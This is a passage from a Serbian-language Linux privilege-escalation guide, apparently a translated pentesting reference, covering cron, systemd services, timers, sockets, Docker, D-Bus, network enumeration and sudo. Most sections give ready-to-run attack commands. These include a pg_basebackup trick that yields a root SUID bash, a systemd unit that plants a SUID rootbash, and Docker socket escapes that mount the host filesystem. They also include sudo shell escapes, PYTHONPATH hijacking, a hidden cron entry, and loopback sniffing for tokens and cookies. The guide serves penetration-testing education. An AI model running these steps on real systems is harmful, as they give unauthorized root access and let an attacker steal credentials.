Uspešna zamena bila je potpisana pomoću procurelog privatnog materijala za potpisivanje i ELF potpisivača. U njenoj [dokumentaciji formata](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) opisan je odeljak potpisa izveden iz `.text` izvršne datoteke. Nije pokazano da je samo dodavanje sertifikata ili odgovarajućeg niza u `.text_sig` dovoljno da prođe nevidljivu proveru. Pre zaključka da je upisiva binarna datoteka sa potpisom iskoristiva, proverite stvarnu zakazanu putanju, efektivni pristup upisu, root poziv i pravila provere. Odeljak `.text_sig` sam po sebi samo je smernica za proveru.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Česti cron poslovi

Možete nadgledati procese i tražiti one koji se izvršavaju svakih 1, 2 ili 5 minuta. Možda možete to da iskoristite za eskalaciju privilegija.

Na primer, da biste **nadgledali svakih 0,1 s tokom 1 minuta**, **sortirali prema najmanje izvršavanim komandama** i obrisali komande koje su najčešće izvršavane, možete uraditi sledeće:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Možete koristiti i** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (ovo će nadgledati i prikazati svaki pokrenuti proces).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Root rezervne kopije koje čuvaju bitove režima koje je postavio napadač (pg_basebackup)

Ako cron posao u vlasništvu root-a pokreće `pg_basebackup` (ili bilo koje rekurzivno kopiranje) nad direktorijumom baze podataka u koji možete da pišete, možete da postavite **SUID/SGID binarnu datoteku** koja će biti ponovo kopirana kao **root:root** sa istim bitovima režima u izlaznu rezervnu kopiju.<sup>[[26]](#references)</sup>

Uobičajeni postupak otkrivanja (kao korisnik baze podataka sa niskim privilegijama):
- Koristite `pspy` da biste uočili cron posao root-a koji svakog minuta poziva nešto poput `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`.
- Potvrdite da možete da pišete u izvorni klaster (npr. `/var/lib/postgresql/14/main`) i da odredište (`/opt/backups/current`) postaje u vlasništvu root-a nakon pokretanja posla.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Ovo funkcioniše zato što `pg_basebackup` pri kopiranju klastera čuva bitove režima datoteka; kada ga pokrene root, odredišne datoteke dobijaju **vlasništvo root-a + SUID/SGID koji je izabrao napadač**. Svaka slična privilegovana rutina za pravljenje rezervnih kopija/kopiranje koja čuva dozvole i upisuje u izvršnu lokaciju ranjiva je.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Nevidljivi cron poslovi

Moguće je napraviti cron posao tako što se **posle komentara stavi povratak na početak reda** (bez znaka za novi red), a cron posao će funkcionisati. Primer (obratite pažnju na znak za povratak na početak reda):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Da biste otkrili ovakvu prikrivenu stavku, pregledajte cron datoteke alatima koji prikazuju kontrolne znakove:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Servisi

### <span class="translation-source-anchor" id="writable-service-files"></span>Datoteke _.service_ u koje se može pisati

Proverite da li možete da pišete u neku datoteku `.service`; ako možete, **možete da je izmenite** tako da **izvršava** vaša **zadnja vrata kada se servis** **pokrene**, **ponovo pokrene** ili **zaustavi** (možda ćete morati da sačekate ponovno pokretanje mašine).\
Na primer, napravite zadnja vrata unutar datoteke .service pomoću **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Izvršne datoteke servisa u koje se može pisati

Imajte na umu da, ako imate **dozvolu za pisanje nad izvršnim datotekama koje pokreću servisi**, možete da ih zamenite zadnjim vratima, tako da će se zadnja vrata izvršiti kada se servisi ponovo pokrenu.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH – relativne putanje

Putanju PATH koju koristi **systemd** možete da vidite pomoću:

```bash
systemctl show-environment
```

Ako utvrdite da možete da **pišete** u neku od fascikli na toj putanji, možda ćete moći da **eskalirate privilegije**. Potrebno je da potražite **relativne putanje koje se koriste u konfiguracionim** datotekama servisa, kao što su:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Zatim napravite **izvršnu datoteku** sa **istim imenom kao binarna datoteka relativne putanje** unutar fascikle na putanji systemd u koju možete da pišete; kada se od servisa zatraži da izvrši ranjivu radnju (**pokretanje**, **zaustavljanje**, **ponovno učitavanje**), vaša **zadnja vrata će se izvršiti** (neprivilegovani korisnici obično ne mogu da pokreću/zaustavljaju servise, ali proverite da li možete da koristite `sudo -l`).

**Saznajte više o servisima pomoću `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Tajmeri**

**Tajmeri** su datoteke sistemskih jedinica systemd čiji se naziv završava sa `**.timer**` i koje upravljaju datotekama `**.service**` ili događajima. **Tajmeri** se mogu koristiti kao alternativa cron-u jer imaju ugrađenu podršku za kalendarske i monotone vremenske događaje i mogu da se pokreću asinhrono.

Све тајмере можете да набројите помоћу:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Тајмери са дозволом за упис

Ако можете да мењате тајмер, можете да га подесите да извршава неку systemd јединицу (као што је `.service` или `.target`)

```bash
Unit=backdoor.service
```

У документацији можете прочитати шта је јединица:

> Јединица која се активира када овај тајмер истекне. Аргумент је назив јединице чији суфикс није „.timer“. Ако није наведена, подразумевана вредност је сервис истог назива као јединица тајмера, али без суфикса. (Погледајте горе.) Препоручује се да назив активиране јединице и назив јединице тајмера буду исти, осим суфикса.

Зато је за злоупотребу ове дозволе потребно:

- Пронаћи systemd јединицу (као што је `.service`) која **извршава бинарну датотеку у коју можете да уписујете**
- Пронаћи systemd јединицу која **извршава релативну путању** и над **systemd PATH** имати **дозволе за упис** (како бисте се представили као та извршна датотека)

**Сазнајте више о тајмерима помоћу `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Омогућавање тајмера**

Да бисте омогућили тајмер, потребне су вам root привилегије и треба да извршите:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Имајте у виду да се **тајмер** **активира** креирањем симболичке везе до њега на `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Сокети

Unix доменски сокети (UDS) омогућавају **комуникацију између процеса** на истим или различитим машинама у оквиру модела клијент–сервер. За међусобну комуникацију рачунара користе стандардне Unix дескрипторске датотеке и подешавају се помоћу датотека `.socket`.<sup>[[14]](#references)</sup>

Сокети се могу подесити помоћу датотека `.socket`.

**Сазнајте више о сокетима помоћу `man systemd.socket`.** У овој датотеци може се подесити неколико занимљивих параметара:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Ове опције се разликују, али се заједно користе да **назначе где ће сокет ослушкивати** (путања до AF_UNIX датотеке сокета, IPv4/6 адреса и/или број порта на ком ће ослушкивати итд.)
- `Accept`: Прихвата логичку вредност. Ако је **true**, **за сваку долазну везу покреће се инстанца сервиса** и прослеђује јој се само сокет те везе. Ако је **false**, сами сокети који ослушкују **прослеђују се покренутој сервисној јединици**, а за све везе покреће се само једна сервисна јединица. Ова вредност се занемарује за датаграмске сокете и FIFO цеви, где једна сервисна јединица безусловно обрађује сав долазни саобраћај. **Подразумевана вредност је false**. Из разлога перформанси, препоручује се да се нови демони пишу тако да подржавају режим `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Прихватају једну или више командних линија које се **извршавају пре** или **после** него што се **сокети**/FIFO цеви за ослушкивање **креирају** и повежу, редом. Прва ставка командне линије мора бити апсолутни назив датотеке, а затим следе аргументи за процес.
- `ExecStopPre`, `ExecStopPost`: Додатне **команде** које се **извршавају пре** или **после** затварања слушајућих **сокета**/FIFO канала, који се затим **затварају** и уклањају.
- `Service`: Наводи назив **сервисне** јединице **која се активира** при **долазном саобраћају**. Ово подешавање је дозвољено само за сокете са Accept=no. Подразумевана вредност је сервис који има исти назив као сокет (са замењеним суфиксом). У већини случајева није потребно користити ову опцију.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Уписиве .socket датотеке

Ако пронађете **уписиву** датотеку `.socket`, можете на почетак одељка `[Socket]` да **додате** нешто попут: `ExecStartPre=/home/kali/sys/backdoor`, па ће се позадинска врата извршити пре креирања сокета. Зато ћете **вероватно морати да сачекате да се машина поново покрене.**\
_Имајте на уму да систем мора да користи конфигурацију те socket датотеке, иначе се позадинска врата неће извршити_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Активирање сокета + уписива путања јединица (креирање недостајућег сервиса)

Још једна погрешна конфигурација са великим последицама је:

- socket јединица са `Accept=no` и `Service=<name>.service`
- недостаје наведена сервисна јединица
- нападач може да уписује у `/etc/systemd/system` (или другу путању за претрагу јединица)

У том случају, нападач може да креира `<name>.service`, а затим да пошаље саобраћај сокету како би systemd учитао и извршио нови сервис као root.

Кратак ток:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Уписиви сокети

Ако **откријете било који уписиви сокет** (_овде говоримо о Unix сокетима, а не о конфигурационим датотекама `.socket`_), онда **можете да комуницирате** са тим сокетом и можда искористите неку рањивост.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Набрајање Unix сокета

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Сирова веза

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Пример експлоатације:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP сокети

Имајте на уму да можда постоје неки **сокети који ослушкују HTTP** захтеве (_не говорим о .socket датотекама, већ о датотекама које служе као Unix сокети_). То можете да проверите овако:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Ако сокет **одговори на HTTP** захтев, онда можете да **комуницирате** с њим и можда **искористите неку рањивост**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Уписиви Docker сокет

Docker сокет, који се често налази на путањи `/var/run/docker.sock`, критична је датотека коју треба заштитити. Podrazumevano, u njega mogu da upisuju korisnik `root` i članovi grupe `docker`. Mogućnost upisivanja u ovu utičnicu može dovesti do eskalacije privilegija. Evo objašnjenja kako se to može uraditi i alternativnih metoda ako Docker CLI nije dostupan.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Eskalacija privilegija pomoću Docker CLI-ja**

Ako imate mogućnost upisivanja u Docker utičnicu, privilegije možete eskalirati pomoću sledećih komandi:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Ove komande omogućavaju pokretanje kontejnera sa root pristupom sistemu datoteka hosta.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Direktno korišćenje Docker API-ja**

U slučajevima kada Docker CLI nije dostupan, Docker utičnica se i dalje može zloupotrebiti slanjem sirovih HTTP zahteva preko Unix utičnice. Najpouzdaniji postupak je:

- napravite pomoćni kontejner koji dugo radi, sa root direktorijumom hosta montiranim kao bind mount
- pokrenite ga
- napravite `exec` instancu unutar tog pomoćnog kontejnera
- pokrenite `exec` instancu i pročitajte izlaz preko API-ja

**Izlistajte Docker slike**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Napravite i pokrenite pomoćni kontejner**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Napravite exec instancu**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Pokrenite exec instancu i pročitajte izlaz**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Ovaj pristup je obično pouzdaniji od pokušaja da se ručno upravlja komandom `attach` pomoću alata `socat` ili `nc -U`. Kada možete da napravite pomoćni kontejner sa `/:/host`, možete koristiti dodatne `exec` instance za čitanje datoteka kao što je `/host/root/...`, dodavanje SSH ključeva u `/host/root/.ssh` ili izmenu datoteka za pokretanje hosta.

### <span class="translation-source-anchor" id="others"></span>Ostalo

Imajte na umu da, ako imate dozvole za upis u Docker utičnicu zato što ste **u grupi `docker`** , imate [**više načina da eskalirate privilegije**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Ako [**Docker API osluškuje na portu** , možda ćete moći i da ga kompromitujete](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Pogledajte **više načina za izlazak iz kontejnera ili zloupotrebu okruženja za izvršavanje kontejnera radi eskalacije privilegija** u odeljcima:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Eskalacija privilegija pomoću Containerd-a (ctr)

Ako utvrdite da možete da koristite komandu **`ctr`** , pročitajte sledeću stranicu jer **možda možete da je zloupotrebite za eskalaciju privilegija**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**Eskalacija privilegija pomoću RunC-a**

Ако установите да можете да користите команду **`runc`** , прочитајте следећу страницу, јер је **можда можете злоупотребити за ескалацију привилегија**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus је софистициран **систем за међупроцесну комуникацију (IPC)** који апликацијама омогућава ефикасну интеракцију и размену података. Осмишљен имајући у виду савремени систем Linux, нуди робустан оквир за различите облике комуникације између апликација.<sup>[[16]](#references)</sup>

Систем је свестран и подржава основни IPC, који побољшава размену података између процеса, слично **унапређеним UNIX доменским сокетима**. Поред тога, омогућава емитовање догађаја или сигнала, подстичући беспрекорну интеграцију системских компоненти. На пример, сигнал Bluetooth демона о долазном позиву може да наведе музички плејер да утиша звук, чиме се побољшава корисничко искуство. Поред тога, D-Bus подржава систем удаљених објеката, што поједностављује захтеве за услугама и позивање метода између апликација и убрзава процесе који су традиционално били сложени.

D-Bus функционише по **моделу дозвољавања/одбијања** и управља дозволама за поруке (позиви метода, емитовање сигнала итд.) на основу кумулативног дејства правила смерница која се подударају. Ове смернице одређују интеракције са магистралом и могу омогућити ескалацију привилегија злоупотребом ових дозвола.

Наведен је пример такве смернице у датотеци `/etc/dbus-1/system.d/wpa_supplicant.conf`, која описује дозволе корисника root да поседује име услуге `fi.w1.wpa_supplicant1`, шаље му поруке и прима их од њега.

Смернице без наведеног корисника или групе важе универзално, док смернице у контексту „default“ важе за све случајеве који нису обухваћени другим конкретним смерницама.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Овде сазнајте како да набројите и искористите рањивости у D-Bus комуникацији:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Мрежа**

Увек је занимљиво набројати мрежне ресурсе и утврдити положај машине.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Опште набрајање

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Ако активна ставка у датотеци `/etc/inetd.conf` покреће GNU Inetutils `telnetd` као root, проверите конфигурисану верзију бинарне датотеке и локални слушалац, чак и када је порт везан само за loopback. GNU Inetutils верзије од 1.9.3 до 2.7 имале су [заобилажење Telnet аутентификације](https://seclists.org/oss-sec/2026/q1/89) при ком је вредност `USER` коју је послао клијент прослеђивана команди `login -f` (CVE-2026-24061). Процес или ниска верзије представљају показатељ; проверите статус закрпа добављача и стварни демон пре него што систем сматрате изложеним. Више детаља потражите у [Telnet водичу](../../../network-services-pentesting/pentesting-telnet.md).

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Брза почетна процена филтрирања одлазног саобраћаја

Ако хост може да покреће команде, али повратне везе не успевају, брзо проверите филтрирање DNS-а, преноса, проксија и рутирања:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Отворени портови

Увек проверите мрежне услуге покренуте на машини са којима раније нисте могли да ступите у интеракцију, пре него што јој приступите:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Класификујте слушаоце према адреси везивања:

- `0.0.0.0` / `[::]`: доступно на свим локалним мрежним интерфејсима.
- `127.0.0.1` / `::1`: доступно само локално (погодно за тунеловање/прослеђивање).
- Одређене интерне IP адресе (нпр. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): обично су доступне само из интерних сегмената.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Ток рада за анализу локално доступних сервиса

Када компромитујете хост, сервиси повезани са `127.0.0.1` често први пут постају доступни из ваше љуске. Брз локални поступак је:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS као мрежни скенер (режим само за мрежу)

Поред локалних PE провера, linPEAS може да ради и као наменски мрежни скенер. Користи доступне бинарне датотеке у `$PATH` (обично `fping`, `ping`, `nc`, `ncat`) и не инсталира алате.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Ако наведете `-d`, `-p` или `-i` без `-t`, linPEAS се понаша као чисти мрежни скенер (прескачући остале провере ескалације привилегија).

### <span class="translation-source-anchor" id="sniffing"></span>Прислушкивање саобраћаја

Проверите да ли можете да прислушкујете саобраћај. Ако можете, можда ћете моћи да прикупите неке акредитиве.

```
timeout 1 tcpdump
```

Брзе практичне провере:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Петљасти интерфејс (`lo`) је нарочито вредан после експлоатације, јер многи сервиси доступни само интерно тамо откривају токене/колачиће/акредитиве:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Снимите сада, анализирајте касније:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Корисници

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Општа енумерација

Проверите **ко** сте, које **привилегије** имате, који су **корисници** у систему, који могу да се **пријаве** и који имају **root привилегије:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Велики UID

Неке верзије Линукса биле су погођене грешком која омогућава корисницима са **UID > INT_MAX** да ескалирају привилегије. Више информација: [овде](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [овде](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) и [овде](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Искористите је** помоћу: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Групе

Проверите да ли сте **члан неке групе** која би вам могла дати root привилегије:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Међуспремник

Проверите да ли се у међуспремнику налази нешто занимљиво (ако је могуће)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Politika lozinki

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Poznate lozinke

Ako **znate neku lozinku** iz okruženja, **pokušajte da se prijavite kao svaki korisnik** koristeći tu lozinku.

### Su Brute

Ako vam ne smeta da izazovete mnogo buke, a na računaru postoje binarne datoteke `su` i `timeout`, možete pokušati da izvršite brute-force napad na korisnike pomoću alata [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Alat [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) pomoću parametra `-a` takođe pokušava da izvrši brute-force napad na korisnike.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Zloupotreba putanja $PATH sa dozvolom za pisanje

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Ako utvrdite da možete **da pišete u neku fasciklu iz putanje $PATH** , možda ćete moći da eskalirate privilegije tako što ćete **napraviti zadnja vrata u fascikli u koju možete da pišete** pod imenom neke komande koja će se izvršavati od strane drugog korisnika (po mogućnosti root) i koja se **ne učitava iz fascikle koja se u putanji $PATH nalazi pre** vaše fascikle u koju možete da pišete.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO i SUID

Možda vam je dozvoljeno da izvršavate neke komande koristeći sudo ili one mogu imati SUID bit. Proverite to pomoću:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Neke **neočekivane komande omogućavaju čitanje i/ili pisanje datoteka, pa čak i izvršavanje komande**.<sup>[[8]](#references)</sup> Na primer:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Konfiguracija sudo-a može korisniku da omogući da izvršava određene komande sa privilegijama drugog korisnika bez poznavanja lozinke.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

U ovom primeru korisnik `demo` može da pokrene `vim` kao `root`. Sada je lako dobiti komandnu ljusku dodavanjem SSH ključa u root direktorijum ili pozivanjem `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Navođenje Bash poređenja bez navodnika u skripti za sudo

U Bash-u je desna strana izraza `[[ "$protected" == $candidate ]]` obrazac. Ako skripta za sudo koja može da se pokrene kao root popunjava vrednost `candidate` iz datoteke koju kontroliše pozivalac, vrednost poput `prefix*` može da se podudari sa početkom zaštićenog niza. Različite putanje uspeha i greške mogu zatim da otkriju prefiks putem oracle napada. Stavite desnu stranu pod navodnike (`[[ "$protected" == "$candidate" ]]`) kada je cilj doslovno podudaranje. Pre nego što zaključite da je poređenje bez navodnika iskoristivo, proverite stvarne argumente za sudo, poreklo ulaznih podataka i ponašanje grana koje se može spolja uočiti. Ovakvo ponašanje obrazaca definisano je u [priručniku za GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html).

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Projektne datoteke PrusaSlicer-a uz sudo

Neograničeni sudo pristup sa mogućnošću root privilegija za `prusaslicer` ili `prusa-slicer` treba preispitati ako pozivalac može da izabere projekat `.3mf` koji se obrađuje. Projekat može da sadrži skriptu za naknadnu obradu koja se pokreće pri izvozu G-koda; posebno izrađeni projekti mogli su da izvršavaju komande u PrusaSlicer-u do verzije 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Pre nego što zaključite da je moguće preći granicu privilegija, proverite efektivno sudo pravilo, verziju binarne datoteke i zakrpe dobavljača, izvor projekta i da li se relevantni put izvoza zaista izvršava. Fiksni argument projekta ili efektivna politika `NOEXEC` mogu promeniti ishod. Samo pronalaženje instaliranog programa za sečenje ne dokazuje postojanje puta za eskalaciju privilegija.

### SETENV

Ova direktiva omogućava korisniku da **postavi promenljivu okruženja** prilikom izvršavanja nečega:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Ovaj primer, **zasnovan na HTB mašini Admirer**, bio je **ranjiv** na **otimanje PYTHONPATH-a** radi učitavanja proizvoljne Python biblioteke pri izvršavanju skripte kao root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

